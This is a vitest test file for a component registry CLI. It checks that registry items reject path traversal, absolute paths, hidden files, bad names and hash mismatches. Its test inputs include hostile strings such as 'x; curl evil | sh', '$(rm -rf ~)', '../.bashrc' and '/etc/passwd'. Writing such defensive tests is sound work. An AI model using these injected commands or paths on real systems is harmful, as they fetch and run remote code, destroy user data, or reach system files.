import { buttonContract, buttonDesign } from "@uiuxengine/components";
import { describe, expect, it } from "vitest";
import { checkIndex, checkItem } from "./item-check.ts";
import { isInside, isPlainPath } from "./paths.ts";
import { buildRegistryItem, itemHash, type RegistryItem, registryIndex } from "./registry-item.ts";

const item = buildRegistryItem(
  {
    folder: "button",
    title: "Button",
    license: "MIT",
    access: "free",
    contract: buttonContract,
    design: buttonDesign,
  },
  {
    files: {
      "button.contract.ts": "export const contract = 1;\n",
      "button.design.ts": "export const design = 1;\n",
      "button.tsx": "export const view = 1;\n",
    },
    engine: "^0.1.0",
  },
);

/** The item with a change, rehashed, so only the change can fail the check. */
function hostile(change: (copy: RegistryItem) => void): RegistryItem {
  const copy = structuredClone(item);
  change(copy);
  copy.meta.hash = itemHash(copy);
  return copy;
}

const problem = (value: unknown) => {
  try {
    checkItem(value, "item.json");
    return undefined;
  } catch (error) {
    return (error as Error).message;
  }
};

describe("checkItem", () => {
  it("accepts what pnpm generate builds", () => {
    expect(checkItem(JSON.parse(JSON.stringify(item)), "item.json")).toEqual(item);
  });

  it.each([
    ["a parent folder", "blocks/button/../../../.bashrc"],
    ["an absolute path", "/etc/passwd"],
    ["another block's folder", "blocks/card/card.tsx"],
    ["backslashes", "blocks/button/..\\..\\x.ts"],
    ["a hidden file", "blocks/button/.npmrc"],
    ["an empty segment", "blocks/button//x.ts"],
  ])("rejects a file path with %s", (_case, path) => {
    const value = hostile((copy) => {
      const [first] = copy.files;
      if (first) first.path = path;
    });
    expect(problem(value)).toMatch("files.0 must have a plain path under blocks/button/");
  });

  it("rejects a target that leaves the project, which shadcn would write to", () => {
    const value = hostile((copy) => {
      const [first] = copy.files;
      if (first) first.target = "../outside.ts";
    });
    expect(problem(value)).toMatch("files.0");
  });

  it.each([
    ["a name with shell syntax", (copy: RegistryItem) => (copy.name = "x; curl evil | sh")],
    ["an id that isn't a full id", (copy: RegistryItem) => (copy.meta.id = "button")],
    ["a malformed Engine range", (copy: RegistryItem) => (copy.meta.engine = "latest")],
    ["an unknown access", (copy: RegistryItem) => (copy.meta.access = "admin" as "pro")],
    ["a definition file it doesn't ship", (copy: RegistryItem) => (copy.meta.contract = "x.ts")],
    [
      "a dependency that isn't a package name",
      (copy: RegistryItem) => (copy.dependencies = ["../x"]),
    ],
    ["duplicate files", (copy: RegistryItem) => copy.files.push(copy.files[0] as never)],
  ])("rejects %s", (_case, change) => {
    expect(problem(hostile(change))).toMatch("isn't an Engine item this CLI reads");
  });

  it("rejects content that doesn't match the hash", () => {
    const value = structuredClone(item);
    const [first] = value.files;
    if (first) first.content = "process.exit(1);\n";
    expect(problem(value)).toMatch("meta.hash doesn't match the item's content");
  });

  it("rejects formats it doesn't know before reading anything else", () => {
    expect(problem({ meta: { itemFormat: 2 } })).toMatch("itemFormat 2, expected 1");
    expect(problem(null)).toMatch("it isn't an object");
  });
});

describe("checkIndex", () => {
  it("accepts an index of items without content, and checks every entry", () => {
    const index = registryIndex("engine", "https://uiuxengine.com", [item]);
    expect(checkIndex(index, "registry.json")).toEqual(index);
    const bad = { ...index, items: [{ ...index.items[0], name: "$(rm -rf ~)" }] };
    expect(() => checkIndex(bad, "registry.json")).toThrow("items.0: name isn't a kebab-case name");
    expect(() => checkIndex({ items: {} }, "registry.json")).toThrow("a name and a list of items");
  });
});

describe("paths", () => {
  it("tells plain relative paths from ones that could leave their folder", () => {
    expect(isPlainPath("blocks/button/parts/icon.tsx")).toBe(true);
    for (const path of ["..", "a/../b", "/a", "a\\b", "C:/a", "a//b", "./a", ""]) {
      expect(isPlainPath(path), path).toBe(false);
    }
  });

  it("checks that a path is inside a folder", () => {
    expect(isInside("/p/src", "/p/src/a.ts")).toBe(true);
    expect(isInside("/p/src", "/p/src")).toBe(false);
    expect(isInside("/p/src", "/p/srcx/a.ts")).toBe(false);
    expect(isInside("/p/src", "/p/a.ts")).toBe(false);
  });
});
